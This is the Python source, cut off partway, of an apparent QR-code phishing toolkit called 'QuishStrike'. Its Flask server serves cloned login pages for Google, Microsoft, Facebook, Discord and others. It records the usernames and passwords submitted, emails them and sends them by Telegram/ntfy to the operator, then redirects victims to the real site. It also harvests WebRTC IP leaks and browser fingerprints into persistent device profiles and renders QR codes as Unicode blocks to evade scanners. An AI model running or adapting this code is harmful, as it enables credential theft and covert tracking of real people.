#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════╗
║   QuishStrike — ASCII/Unicode QR Phishing Toolkit                ║
║   Evasion: Unicode block QR codes bypass OCR / image scanners    ║
║   Tunnel: Tunnelmole → localhost.run → LAN fallback              ║
║   Recon: Server-side IP + WebRTC leak + Device FP + Correlation  ║
║   Integration: designed for TensorGate [Q] menu                  ║
║   For authorized security testing only                           ║
╚══════════════════════════════════════════════════════════════════╝
"""

from pathlib import Path
import os
import sys
import re
import json
import time
import uuid
import socket
import hashlib
import sqlite3
import threading
import subprocess
import argparse
import atexit
import signal as _signal
import smtplib
import ssl
import shutil
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from datetime import datetime
from typing import Optional, Dict, List

# ── Shared notifier (TensorGate bridge) ───────────────────────────────────────
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
try:
    from shared_notify import notify
except Exception:
    def notify(*a, **kw):
        pass

# ── Third-party ──────────────────────────────────────────────────────────────
try:
    import qrcode
    from qrcode.constants import ERROR_CORRECT_H
    from qrcode.image.styledpil import StyledPilImage
    from qrcode.image.styles.moduledrawers import RoundedModuleDrawer
    from qrcode.image.styles.colormasks import SolidFillColorMask
    from PIL import Image
except ImportError:
    print("[!] Missing dependencies. Run: pip install -r requirements.txt")
    sys.exit(1)

try:
    from flask import (Flask, request, redirect, make_response,
                       render_template_string, render_template)
except ImportError:
    print("[!] Flask not installed. Run: pip install flask")
    sys.exit(1)

try:
    import requests
except ImportError:
    print("[!] requests not installed. Run: pip install requests")
    sys.exit(1)

# ── ANSI ────────────────────────────────────────────────────────────────────
G = "\033[92m"
R = "\033[91m"
B = "\033[94m"
Y = "\033[93m"
M = "\033[95m"
C = "\033[96m"
END = "\033[0m"
DIM = "\033[2m"
BOLD = "\033[1m"

# ── Paths ──────────────────────────────────────────────────────────────────
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATES_DIR = os.path.join(BASE_DIR, "templates")
STATIC_DIR = os.path.join(BASE_DIR, "static")
LOGS_DIR = os.path.join(BASE_DIR, "logs")
DB_PATH = os.path.join(LOGS_DIR, "captures.db")

# ── Config ─────────────────────────────────────────────────────────────────
DEFAULT_CONFIG = {
    "exfil": {
        "email": {"enabled": True, "smtp_host": "smtp.gmail.com", "smtp_port": 587,
                  "smtp_user": "YOUR_EMAIL", "smtp_pass": "",
                  "to": "YOUR_EMAIL"},
        "telegram": {"enabled": True,
                     "bot_token": "YOUR_BOT_TOKEN",
                     "chat_id": "YOUR_CHAT_ID"}
    },
    "server": {"host": "0.0.0.0", "port": 8080, "redirect_delay": 0.8},
    "tunnel": {"provider": "auto",
               "tmole_path": "tmole",
               "cloudflared_path": "cloudflared",
               "ngrok_path": "ngrok",
               "loclx_path": "loclx"},
    "qr": {"dark_char": "█", "light_char": " ", "use_unicode_blocks": True, "border": 2}
}

def load_config() -> dict:
    """Load QuishStrike settings from TensorGate's shared config.

    QuishStrike no longer keeps its own config file; its settings live
    under the "quishstrike" key in TensorGate's config.json so there is
    a single file to administer.
    """
    from core.config import load_subproject_config

    return load_subproject_config("quishstrike", DEFAULT_CONFIG)

CONFIG = load_config()

# =============================================================================
# TUNNEL LIFECYCLE MANAGEMENT
# =============================================================================
_tunnel_proc = None
_tunnel_url  = None
_tunnel_lock = threading.Lock()

def _drain_pipe(proc):
    try:
        for _line in iter(proc.stdout.readline, ""):
            pass
    except Exception:
        pass

def _cleanup_tunnel():
    global _tunnel_proc, _tunnel_url
    with _tunnel_lock:
        proc = _tunnel_proc
        _tunnel_proc = None
        _tunnel_url = None
    if proc and proc.poll() is None:
        try:
            proc.terminate()
            try:
                proc.wait(timeout=4)
            except subprocess.TimeoutExpired:
                proc.kill()
                try:
                    proc.wait(timeout=2)
                except Exception:
                    pass
        except Exception:
            pass

def _register_cleanup_handlers():
    atexit.register(_cleanup_tunnel)

    def _signal_cleanup(sig, frame):
        print(f"\n{Y}[*] Signal received — tearing down tunnel...{END}")
        _cleanup_tunnel()
        _signal.signal(sig, _signal.SIG_DFL)
        sys.exit(0)

    try:
        _signal.signal(_signal.SIGINT,  _signal_cleanup)
        _signal.signal(_signal.SIGTERM, _signal_cleanup)
    except ValueError:
        pass

_register_cleanup_handlers()


# ── Network helpers ────────────────────────────────────────────────────────
def get_lan_ip() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(0.5)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def find_free_port(start: int = 8080, attempts: int = 100) -> int:
    for p in range(start, start + attempts):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(0.3)
            if s.connect_ex(("127.0.0.1", p)) != 0:
                return p
    return start


# ── Template registry ─────────────────────────────────────────────────────
TEMPLATE_REGISTRY = {
    "google":    {"name": "Google",         "logo": "G", "official": "https://accounts.google.com/signin"},
    "microsoft": {"name": "Microsoft",      "logo": "M", "official": "https://login.microsoftonline.com"},
    "nvidia":    {"name": "NVIDIA",         "logo": "N", "official": "https://login.nvidia.com"},
    "hotmail":   {"name": "Hotmail",        "logo": "H", "official": "https://outlook.live.com/owa/"},
    "zoho":      {"name": "Zoho Mail",      "logo": "Z", "official": "https://accounts.zoho.com/signin"},
    "deepseek":  {"name": "DeepSeek",       "logo": "D", "official": "https://chat.deepseek.com/sign_in"},
    "youtube":   {"name": "YouTube",        "logo": "▶", "official": "https://accounts.google.com/signin"},
    "discord":   {"name": "Discord",        "logo": "D", "official": "https://discord.com/login"},
    "instagram": {"name": "Instagram",      "logo": "I", "official": "https://www.instagram.com/accounts/login/"},
    "facebook":  {"name": "Facebook",       "logo": "f", "official": "https://www.facebook.com/login/"},
    "generic":   {"name": "Generic Login",  "logo": "•", "official": "https://example.com/login"},
}

# =============================================================================
# NETWORK-LEVEL CORRELATION
# =============================================================================
def compute_device_id(fp: dict) -> str:
    """
    Deterministic device identifier built from the highest-entropy signals.
    The same physical device always hashes to the same value, even if the
    victim switches networks or clears cookies.
    """
    parts = [
        str(fp.get("canvas",  "")),
        str(fp.get("audio",   "")),
        str(fp.get("gpu_r",   "")),
        str(fp.get("gpu_v",   "")),
        str(fp.get("platform","")),
        str(fp.get("cpu",     "")),
    ]
    raw = "|".join(parts).encode("utf-8")
    return hashlib.sha256(raw).hexdigest()[:16]


def get_session_device_id(session_id: str) -> Optional[str]:
    """
    Look up the device_id previously associated with a session cookie.
    Used to correlate a /login POST with the fingerprint that fired
    moments earlier from the same page load.
    """
    if not session_id:
        return None
    c = DB.cursor()
    c.execute("SELECT device_id FROM fingerprints WHERE session_id = ? "
              "AND device_id IS NOT NULL ORDER BY id DESC LIMIT 1",
              (session_id,))
    row = c.fetchone()
    return row[0] if row else None


def update_device_profile(device_id: str, ip: str, template: str,
                          fp: Optional[dict] = None, session_id: str = "",
                          campaign_id: str = "") -> dict:
    """
    Insert or update the aggregated profile for a device.
    Returns a correlation summary suitable for exfiltration.
    """
    now = datetime.now().isoformat()
    fp  = fp or {}
    c = DB.cursor()

    c.execute("SELECT device_id, first_seen, last_seen, visit_count, "
              "ips_seen, templates_seen, gpu_renderer, platform, timezone "
              "FROM device_profiles WHERE device_id = ?", (device_id,))
    row = c.fetchone()

    if row is None:
        # ── Brand new device ─────────────────────────────────────────
        c.execute("""INSERT INTO device_profiles
                     (device_id, first_seen, last_seen, visit_count,
                      ips_seen, templates_seen, emails_seen,
                      gpu_renderer, platform, timezone, user_agent, campaign_id)
                     VALUES (?, ?, ?, 1, ?, ?, '', ?, ?, ?, ?, ?)""",
                  (device_id, now, now, ip, template,
                   _text(fp.get("gpu_r", "")), _text(fp.get("platform", "")),
                   _text(fp.get("tz", "")), _text(fp.get("ua", "")),
                   campaign_id))
        DB.commit()
        return {
            "device_id":          device_id,
            "is_new":             True,
            "visit_count":        1,
            "first_seen":         now,
            "previous_ips":       [],
            "previous_templates": [],
        }
    else:
        # ── Returning device ─────────────────────────────────────────
        visit_count   = row[3] + 1
        prev_ips      = [x for x in (row[4] or "").split(",") if x]
        prev_templates= [x for x in (row[5] or "").split(",") if x]
        old_ips       = list(prev_ips)

        if ip and ip not in prev_ips:
            prev_ips.append(ip)
        if template and template not in prev_templates:
            prev_templates.append(template)

        c.execute("""UPDATE device_profiles
                     SET last_seen = ?, visit_count = ?,
                         ips_seen = ?, templates_seen = ?,
                         gpu_renderer = COALESCE(NULLIF(?, ''), gpu_renderer),
                         platform     = COALESCE(NULLIF(?, ''), platform),
                         timezone     = COALESCE(NULLIF(?, ''), timezone),
                         user_agent   = COALESCE(NULLIF(?, ''), user_agent)
                     WHERE device_id = ?""",
                  (now, visit_count,
                   ",".join(prev_ips), ",".join(prev_templates),
                   _text(fp.get("gpu_r", "")), _text(fp.get("platform", "")),
                   _text(fp.get("tz", "")), _text(fp.get("ua", "")),
                   device_id))
        DB.commit()
        return {
            "device_id":          device_id,
            "is_new":             False,
            "visit_count":        visit_count,
            "first_seen":         row[1],
            "previous_ips":       old_ips,
            "previous_templates": [t for t in prev_templates if t != template],
        }


def record_credential_email(device_id: str, email: str):
    """Append a credential email to the device profile's history."""
    if not device_id or not email:
        return
    c = DB.cursor()
    c.execute("SELECT emails_seen FROM device_profiles WHERE device_id = ?", (device_id,))
    row = c.fetchone()
    if row is None:
        return
    seen = [x for x in (row[0] or "").split(",") if x]
    if email not in seen:
        seen.append(email)
        c.execute("UPDATE device_profiles SET emails_seen = ? WHERE device_id = ?",
                  (",".join(seen), device_id))
        DB.commit()


def format_correlation(corr: Optional[dict]) -> str:
    """Build a human-readable correlation block for Telegram/email."""
    if not corr:
        return ""
    tag = "🆕 *New device*" if corr.get("is_new") else f"🔄 *Returning device* (visit #{corr.get('visit_count', 1)})"
    lines = [
        "",
        "━━━━━━━━━━━━━━━━━━━━",
        "🔗 *Device Correlation*",
        f"  Device ID: `{corr['device_id']}`",
        f"  Status: {tag}",
        f"  First seen: `{corr.get('first_seen','?')}`",
    ]
    if corr.get("previous_ips"):
        lines.append(f"  Previous IPs: `{', '.join(corr['previous_ips'])}`")
    if corr.get("previous_templates"):
        lines.append(f"  Other templates hit: `{', '.join(corr['previous_templates'])}`")
    return "\n".join(lines)


# ── Database ───────────────────────────────────────────────────────────────
def init_db():
    os.makedirs(LOGS_DIR, exist_ok=True)
    conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    conn.executescript("""
        CREATE TABLE IF NOT EXISTS captures (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp TEXT,
            template TEXT,
            email TEXT,
            password TEXT,
            ip TEXT,
            user_agent TEXT,
            referer TEXT,
            session_id TEXT,
            device_id TEXT,
            campaign_id TEXT
        );
        CREATE TABLE IF NOT EXISTS webrtc_leaks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp TEXT,
            template TEXT,
            webrtc_ip TEXT,
            webrtc_type TEXT,
            server_ip TEXT,
            raw_candidate TEXT,
            session_id TEXT,
            device_id TEXT,
            campaign_id TEXT
        );
        CREATE TABLE IF NOT EXISTS fingerprints (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp TEXT,
            template TEXT,
            server_ip TEXT,
            screen_res TEXT,
            dpr REAL,
            color_depth TEXT,
            orientation TEXT,
            touch_points INTEGER,
            cpu_cores INTEGER,
            device_memory REAL,
            platform TEXT,
            gpu_vendor TEXT,
            gpu_renderer TEXT,
            webgl_version TEXT,
            canvas_hash TEXT,
            audio_hash TEXT,
            timezone TEXT,
            tz_offset INTEGER,
            language TEXT,
            languages TEXT,
            user_agent TEXT,
            webdriver INTEGER,
            cookie_enabled INTEGER,
            session_id TEXT,
            device_id TEXT,
            campaign_id TEXT
        );
        CREATE TABLE IF NOT EXISTS device_profiles (
            device_id TEXT PRIMARY KEY,
            first_seen TEXT,
            last_seen TEXT,
            visit_count INTEGER DEFAULT 1,
            ips_seen TEXT,
            templates_seen TEXT,
            emails_seen TEXT,
            gpu_renderer TEXT,
            platform TEXT,
            timezone TEXT,
            user_agent TEXT,
            campaign_id TEXT
        );
        CREATE INDEX IF NOT EXISTS idx_captures_device   ON captures(device_id);
        CREATE INDEX IF NOT EXISTS idx_captures_session  ON captures(session_id);
        CREATE INDEX IF NOT EXISTS idx_fp_device         ON fingerprints(device_id);
        CREATE INDEX IF NOT EXISTS idx_fp_session        ON fingerprints(session_id);
        CREATE INDEX IF NOT EXISTS idx_webrtc_device     ON webrtc_leaks(device_id);
    """)
    conn.commit()
    return conn

DB = init_db()

def log_capture(template: str, email: str, password: str, ip: str,
                ua: str, referer: str,
                session_id: str = "", device_id: str = "",
                campaign_id: str = ""):
    c = DB.cursor()
    c.execute("""INSERT INTO captures
                 (timestamp, template, email, password, ip, user_agent, referer,
                  session_id, device_id, campaign_id)
                 VALUES (?,?,?,?,?,?,?,?,?,?)""",
              (datetime.now().isoformat(), template, email, password, ip, ua, referer,
               session_id, device_id, campaign_id))
    DB.commit()

def log_webrtc_leak(template: str, webrtc_ip: str, webrtc_type: str,
                    server_ip: str, raw_candidate: str,
                    session_id: str = "", device_id: str = "",
                    campaign_id: str = ""):
    c = DB.cursor()
    c.execute("""INSERT INTO webrtc_leaks
                 (timestamp, template, webrtc_ip, webrtc_type, server_ip,
                  raw_candidate, session_id, device_id, campaign_id)
                 VALUES (?,?,?,?,?,?,?,?,?)""",
              (datetime.now().isoformat(), template, webrtc_ip, webrtc_type,
               server_ip, raw_candidate, session_id, device_id, campaign_id))
    DB.commit()

def _scalar(value, default=0):
    """Coerce an untrusted JSON value into something SQLite can store.

    Fingerprint fields arrive as arbitrary JSON from client-side script.
    A nested object or array would abort the whole INSERT with
    "type 'dict' is not supported", silently discarding every field in
    the row, so values are normalized here instead.
    """
    if value is None:
        return default
    if isinstance(value, (dict, list, tuple, set)):
        return default
    if isinstance(value, bool):
        return 1 if value else 0
    if isinstance(value, (int, float, str)):
        return value
    return default


def _text(value, default=""):
    """Coerce an untrusted JSON value into text."""
    if isinstance(value, str):
        return value
    return _scalar(value, default if isinstance(default, str) else "")


def log_fingerprint(template: str, fp: dict, server_ip: str,
                    session_id: str = "", device_id: str = "",
                    campaign_id: str = ""):
    c = DB.cursor()
    c.execute("""INSERT INTO fingerprints
                 (timestamp, template, server_ip, screen_res, dpr, color_depth,
                  orientation, touch_points, cpu_cores, device_memory,
                  platform, gpu_vendor, gpu_renderer, webgl_version,
                  canvas_hash, audio_hash, timezone, tz_offset,
                  language, languages, user_agent, webdriver,
                  cookie_enabled, session_id, device_id, campaign_id)
                 VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
              (datetime.now().isoformat(), template, server_ip,
               _text(fp.get("screen", "")), _scalar(fp.get("dpr", 0)),
               _text(fp.get("color", "")), _text(fp.get("orient", "")),
               _scalar(fp.get("touch", 0)), _scalar(fp.get("cpu", 0)),
               _scalar(fp.get("ram", 0)), _text(fp.get("platform", "")),
               _text(fp.get("gpu_v", "")), _text(fp.get("gpu_r", "")),
               _text(fp.get("webgl", "")), _text(fp.get("canvas", "")),
               _text(fp.get("audio", "")), _text(fp.get("tz", "")),
               _scalar(fp.get("tz_off", 0)), _text(fp.get("lang", "")),
               _text(fp.get("langs", "")), _text(fp.get("ua", "")),
               1 if fp.get("webdriver") else 0,
               1 if fp.get("cookies") else 0,
               session_id, device_id, campaign_id))
    DB.commit()

# ── Exfiltration ───────────────────────────────────────────────────────────
def exfil_email(email: str, password: str, template: str, ip: str,
                corr: Optional[dict] = None):
    cfg = CONFIG["exfil"]["email"]
    if not cfg.get("enabled") or not cfg.get("smtp_pass"):
        return False
    try:
        msg = MIMEMultipart("alternative")
        msg["Subject"] = f"[QuishStrike] {template} — credential captured"
        msg["From"] = cfg["smtp_user"]
        msg["To"] = cfg["to"]
        corr_html = ""
        if corr:
            rows = "".join(f"<tr><td><b>{k}</b></td><td>{v}</td></tr>"
                           for k, v in corr.items() if k != "device_id")
            corr_html = f"""
            <h3 style="color:#2980b9">🔗 Device Correlation</h3>
            <p><b>Device ID:</b> <code>{corr['device_id']}</code></p>
            <table style="font-family:monospace">{rows}</table>
            """
        html = f"""
        <h2 style="color:#c0392b">🎯 Credential Captured</h2>
        <table style="font-family:monospace;border-collapse:collapse">
          <tr><td><b>Template</b></td><td>{template}</td></tr>
          <tr><td><b>Email / User</b></td><td>{email}</td></tr>
          <tr><td><b>Password</b></td><td><code>{password}</code></td></tr>
          <tr><td><b>Client IP</b></td><td>{ip}</td></tr>
          <tr><td><b>Timestamp</b></td><td>{datetime.now().isoformat()}</td></tr>
        </table>
        {corr_html}
        """
        msg.attach(MIMEText(html, "html"))
        ctx = ssl.create_default_context()
        with smtplib.SMTP(cfg["smtp_host"], cfg["smtp_port"], timeout=15) as s:
            s.starttls(context=ctx)
            s.login(cfg["smtp_user"], cfg["smtp_pass"])
            s.sendmail(cfg["smtp_user"], [cfg["to"]], msg.as_string())
        return True
    except Exception as e:
        print(f"{R}[!] Email exfil failed: {e}{END}")
        return False

def exfil_messaging(email: str, password: str, template: str, ip: str,
                    corr: Optional[dict] = None):
    """Capture alert → Telegram AND ntfy.sh via the shared bridge.

    Renamed from exfil_telegram: the single-channel name implied only
    Telegram received the alert, while notify() always delivers to both
    channels.
    """
    text = (
        f"🎯 *QuishStrike Capture*\n"
        f"Template: `{template}`\n"
        f"Email: `{email}`\n"
        f"Password: `{password}`\n"
        f"Client IP: `{ip}`\n"
        f"Time: `{datetime.now().isoformat()}`"
        f"{format_correlation(corr)}"
    )
    notify(text, "QuishStrike — Credential", "dart")
    return True

def exfiltrate(email: str, password: str, template: str, ip: str,
               corr: Optional[dict] = None):
    threading.Thread(target=exfil_email,    args=(email, password, template, ip, corr), daemon=True).start()
    threading.Thread(target=exfil_messaging, args=(email, password, template, ip, corr), daemon=True).start()

def exfil_webrtc(template: str, webrtc_ip: str, webrtc_type: str, server_ip: str,
                 corr: Optional[dict] = None):

    emoji = {"public": "🌍", "local": "🏠", "relay": "🔁"}.get(webrtc_type, "🕵️")
    text = (
        f"{emoji} *QuishStrike — WebRTC IP*\n"
        f"Template: `{template}`\n"
        f"Leaked IP: `{webrtc_ip}` ({webrtc_type})\n"
        f"Server-side IP: `{server_ip}`\n"
        f"Time: `{datetime.now().isoformat()}`"
        f"{format_correlation(corr)}"
    )
    notify(text, "QuishStrike — WebRTC", "globe_with_meridians")

    ecfg = CONFIG["exfil"]["email"]
    if ecfg.get("enabled") and ecfg.get("smtp_pass"):
        try:
            msg = MIMEMultipart("alternative")
            msg["Subject"] = f"[QuishStrike] WebRTC IP leaked — {template} ({webrtc_type})"
            msg["From"] = ecfg["smtp_user"]
            msg["To"] = ecfg["to"]
            corr_html = ""
            if corr:
                rows = "".join(f"<tr><td><b>{k}</b></td><td>{v}</td></tr>"
                               for k, v in corr.items() if k != "device_id")
                corr_html = f"<h3>Device Correlation</h3><p><b>Device ID:</b> <code>{corr['device_id']}</code></p><table>{rows}</table>"
            html = f"""
            <h2 style="color:#8e44ad">🕵️ WebRTC IP Leaked</h2>
            <table style="font-family:monospace">
              <tr><td><b>Template</b></td><td>{template}</td></tr>
              <tr><td><b>Leaked IP</b></td><td><code>{webrtc_ip}</code> ({webrtc_type})</td></tr>
              <tr><td><b>Server-side IP</b></td><td><code>{server_ip}</code></td></tr>
              <tr><td><b>Timestamp</b></td><td>{datetime.now().isoformat()}</td></tr>
            </table>
            {corr_html}
            """
            msg.attach(MIMEText(html, "html"))
            ctx = ssl.create_default_context()
            with smtplib.SMTP(ecfg["smtp_host"], ecfg["smtp_port"], timeout=15) as s:
                s.starttls(context=ctx)
                s.login(ecfg["smtp_user"], ecfg["smtp_pass"])
                s.sendmail(ecfg["smtp_user"], [ecfg["to"]], msg.as_string())
        except Exception:
            pass

def exfil_fingerprint(template: str, fp: dict, server_ip: str,
                      corr: Optional[dict] = None):
    text = (
        f"🖥️ *QuishStrike — Fingerprint*\n"
        f"Template: `{template}`\n"
        f"IP: `{server_ip}`\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"Display: `{fp['screen']}` @ `{fp['dpr']}x`\n"
        f"CPU: `{fp['cpu']}` cores | RAM: `{fp['ram']} GB`\n"
        f"Platform: `{fp['platform']}`\n"
        f"GPU: `{fp['gpu_v']}` → `{fp['gpu_r']}`\n"
        f"Canvas: `{fp['canvas'][:20]}…`\n"
        f"Audio: `{fp['audio']}`\n"
        f"TZ: `{fp['tz']}` (UTC{int(fp['tz_off']):+d})\n"
        f"Lang: `{fp['lang']}`\n"
        f"WebDriver: `{fp['webdriver']}` | Cookies: `{fp['cookies']}`\n"
        f"Time: `{datetime.now().isoformat()}`"
        f"{format_correlation(corr)}"
    )
    notify(text, "QuishStrike — Fingerprint", "desktop_computer")

    ecfg = CONFIG["exfil"]["email"]
    if ecfg.get("enabled") and ecfg.get("smtp_pass"):
        try:
            msg = MIMEMultipart("alternative")
            msg["Subject"] = f"[QuishStrike] Fingerprint — {template}"
            msg["From"] = ecfg["smtp_user"]
            msg["To"] = ecfg["to"]
            rows = "".join(f"<tr><td><b>{k}</b></td><td><code>{v}</code></td></tr>"
                           for k, v in fp.items())
            corr_html = ""
            if corr:
                crow = "".join(f"<tr><td><b>{k}</b></td><td>{v}</td></tr>"
                               for k, v in corr.items() if k != "device_id")
                corr_html = f"<h3>Device Correlation</h3><p><b>Device ID:</b> <code>{corr['device_id']}</code></p><table>{crow}</table>"
            html = f"""
            <h2 style="color:#2980b9">🖥️ Device Fingerprint</h2>
            <table style="font-family:monospace;border-collapse:collapse">{rows}</table>
            {corr_html}
            """
            msg.attach(MIMEText(html, "html"))
            ctx = ssl.create_default_context()
            with smtplib.SMTP(ecfg["smtp_host"], ecfg["smtp_port"], timeout=15) as s:
                s.starttls(context=ctx)
                s.login(ecfg["smtp_user"], ecfg["smtp_pass"])
                s.sendmail(ecfg["smtp_user"], [ecfg["to"]], msg.as_string())
        except Exception:
            pass

# ── ASCII / Unicode QR generator ──────────────────────────────────────────
def generate_ascii_qr(url: str, dark: str = "█", light: str = " ",
                      border: int = 2, ecc=ERROR_CORRECT_H) -> str:
    qr = qrcode.QRCode(version=None, error_correction=ecc, box_size=1, border=border)
    qr.add_data(url)
    qr.make(fit=True)
    matrix = qr.get_matrix()
    return "\n".join("".join(dark if cell else light for cell in row) for row in matrix)


def generate_qr_image(url: str, output: str = "qr.png", logo_path: str = None):
    qr = qrcode.QRCode(version=None, error_correction=ERROR_CORRECT_H, box_size=10, border=4)
    qr.add_data(url)
    qr.make(fit=True)
    if logo_path and os.path.isfile(logo_path):
        img = qr.make_image(
            image_factory=StyledPilImage,
            module_drawer=RoundedModuleDrawer(),
            color_mask=SolidFillColorMask(back_color=(255, 255, 255),
                                          front_color=(0, 0, 0)),
        ).convert("RGB")
        logo = Image.open(logo_path).convert("RGBA")
        qr_w, qr_h = img.size
        logo_size = int(qr_w * 0.22)
        logo.thumbnail((logo_size, logo_size), Image.LANCZOS)
        pos = ((qr_w - logo.size[0]) // 2, (qr_h - logo.size[1]) // 2)
        img.paste(logo, pos, logo)
        img.save(output)
    else:
        qr.make_image(fill_color="black", back_color="white").save(output)
    return output


def generate_html_qr(url: str, dark_color: str = "#000000",
                     light_color: str = "transparent") -> str:
    qr = qrcode.QRCode(error_correction=ERROR_CORRECT_H, box_size=1, border=2)
    qr.add_data(url)
    qr.make(fit=True)
    matrix = qr.get_matrix()
    rows_html = []
    for row in matrix:
        cells = []
        for cell in row:
            if cell:
                cells.append(f'<span style="color:{dark_color}">█</span>')
            else:
                cells.append(f'<span style="color:{light_color}">█</span>')
        rows_html.append("".join(cells))
    body = "<br>".join(rows_html)
    return f'<div style="font-family:monospace;font-size:2px;line-height:2px">{body}</div>'


# ── Flask app ──────────────────────────────────────────────────────────────
def build_app(template: str, campaign_id: str) -> Flask:
    app = Flask(__name__, template_folder=TEMPLATES_DIR, static_folder=STATIC_DIR)
    app.config["TEMPLATE_NAME"] = template
    app.config["CAMPAIGN_ID"] = campaign_id

    meta = TEMPLATE_REGISTRY.get(template, TEMPLATE_REGISTRY["generic"])

    def real_client_ip():
        xff = request.headers.get("X-Forwarded-For", "")
        if xff:
            return xff.split(",")[0].strip()
        for h in ("CF-Connecting-IP", "X-Real-IP", "True-Client-IP"):
            v = request.headers.get(h)
            if v:
                return v.strip()
        return request.remote_addr or "unknown"

    def get_sid():
        """Read the session cookie, or None if absent."""
        return request.cookies.get("qs_sid", "")

    @app.route("/", methods=["GET"])
    def index():
        try:
            html = render_template(f"{template}.html", meta=meta)
        except Exception:
            html = render_template("generic.html", meta=meta)
        resp = make_response(html)
        # Assign a session ID if the visitor doesn't have one yet.
        if not request.cookies.get("qs_sid"):
            resp.set_cookie("qs_sid", str(uuid.uuid4()),
                            max_age=86400, httponly=False, samesite="Lax")
        return resp

    @app.route("/login", methods=["POST"])
    def capture():
        email = (request.form.get("email") or request.form.get("username")
                 or request.form.get("login") or "").strip()
        password = (request.form.get("password") or request.form.get("pass") or "").strip()
        ip       = real_client_ip()
        ua       = request.headers.get("User-Agent", "")
        ref      = request.headers.get("Referer", "")
        sid      = get_sid()

        # Correlate with the fingerprint that fired earlier in this session
        device_id = get_session_device_id(sid)

        corr = None
        if device_id:
            corr = update_device_profile(device_id, ip, template,
                                         session_id=sid, campaign_id=campaign_id)
            record_credential_email(device_id, email)

        if email and password:
            log_capture(template, email, password, ip, ua, ref,
                        session_id=sid, device_id=device_id or "",
                        campaign_id=campaign_id)
            exfiltrate(email, password, template, ip, corr)
            tag = f" [device {device_id}]" if device_id else " [no device link]"
            print(f"{G}[+] Capture: {template} | {email} | {password[:3]}*** | "
                  f"IP: {ip}{tag}{END}")

        time.sleep(CONFIG["server"].get("redirect_delay", 0.8))
        return redirect(meta["official"], code=302)

    @app.route("/collect", methods=["POST"])
    def collect():
        data = request.get_json(silent=True) or {}
        webrtc_ip    = (data.get("webrtc_ip") or "").strip()
        webrtc_type  = (data.get("webrtc_type") or "unknown").strip()
        raw_candidate= (data.get("candidate") or "")[:300]
        server_ip    = real_client_ip()
        sid          = get_sid()

        if not webrtc_ip:
            return "", 204
        if webrtc_ip in ("127.0.0.1", "0.0.0.0") or webrtc_ip.startswith("0."):
            return "", 204

        device_id = get_session_device_id(sid)
        corr = None
        if device_id:
            corr = update_device_profile(device_id, server_ip, template,
                                         session_id=sid, campaign_id=campaign_id)

        type_color = G if webrtc_type == "public" else Y
        print(f"{type_color}[+] WebRTC {webrtc_type} IP: {webrtc_ip}  "
              f"(server-side: {server_ip}){END}")

        try:
            log_webrtc_leak(template, webrtc_ip, webrtc_type, server_ip,
                            raw_candidate, session_id=sid,
                            device_id=device_id or "", campaign_id=campaign_id)
        except Exception as e:
            print(f"{R}[!] DB insert failed: {e}{END}")

        threading.Thread(
            target=exfil_webrtc,
            args=(template, webrtc_ip, webrtc_type, server_ip, corr),
            daemon=True
        ).start()

        return "", 204

    @app.route("/fingerprint", methods=["POST"])
    def fingerprint():
        data = request.get_json(silent=True) or {}
        server_ip = real_client_ip()
        sid       = get_sid()

        # Client-side values are untrusted: they are coerced to scalars
        # here so neither the stored rows nor the console summary is fed a
        # nested object or array.
        def _s(key, default="?"):
            return _scalar(data.get(key, default), default)

        fp = {
            "screen":   f"{_s('screen_width')}x{_s('screen_height')} "
                        f"(avail {_s('avail_width')}x{_s('avail_height')})",
            "dpr":      _s("device_pixel_ratio", 0),
            "color":    f"{_s('color_depth')}bit / {_s('pixel_depth')}bit",
            "orient":   _s("orientation"),
            "touch":    _s("max_touch_points", 0),
            "cpu":      _s("hardware_concurrency", 0),
            "ram":      _s("device_memory", 0),
            "platform": _s("platform"),
            "gpu_v":    _s("gpu_vendor"),
            "gpu_r":    _s("gpu_renderer"),
            "webgl":    _s("webgl_version"),
            "canvas":   str(_s("canvas_hash", ""))[:32],
            "audio":    _s("audio_hash"),
            "tz":       _s("timezone"),
            "tz_off":   _s("timezone_offset", 0),
            "lang":     _s("language"),
            "langs":    _s("languages"),
            "ua":       str(_s("user_agent", ""))[:200],
            "webdriver": bool(data.get("webdriver", False)),
            "cookies":  bool(data.get("cookie_enabled", False)),
            "dnt":      _s("do_not_track", "unknown"),
        }

        # ── Compute device identity and update the aggregate profile ────
        device_id = compute_device_id(fp)
        corr = update_device_profile(device_id, server_ip, template,
                                     fp=fp, session_id=sid,
                                     campaign_id=campaign_id)

        print(f"{G}[+] Fingerprint: {fp['screen']} | CPU:{fp['cpu']} | RAM:{fp['ram']}GB | "
              f"GPU:{str(fp['gpu_r'])[:40]} | TZ:{fp['tz']} | Device:{device_id}{END}")

        try:
            log_fingerprint(template, fp, server_ip,
                            session_id=sid, device_id=device_id,
                            campaign_id=campaign_id)
        except Exception as e:
            print(f"{R}[!] Fingerprint DB insert failed: {e}{END}")

        threading.Thread(
            target=exfil_fingerprint,
            args=(template, fp, server_ip, corr),
            daemon=True
        ).start()

        return "", 204

    return app


# =============================================================================
# TUNNEL (worldwide access)
# =============================================================================
def _read_url_from_proc(proc, url_re, timeout: float = 25) -> Optional[str]:
    deadline = time.time() + timeout
    while time.time() < deadline:
        line = proc.stdout.readline()
        if not line:
            break
        m = url_re.search(line)
        if m:
            return m.group(0)
    return None


def _register_tunnel(proc, url: str, label: str) -> str:
    global _tunnel_proc, _tunnel_url
    with _tunnel_lock:
        _tunnel_proc = proc
        _tunnel_url  = url
    threading.Thread(target=_drain_pipe, args=(proc,), daemon=True).start()
    print(f"{G}[+] {label} tunnel live: {url}{END}")
    return url


def start_tunnel(port: int) -> Optional[str]:
    _cleanup_tunnel()

    # ── Priority 1: Tunnelmole ─────────────────────────────────────────
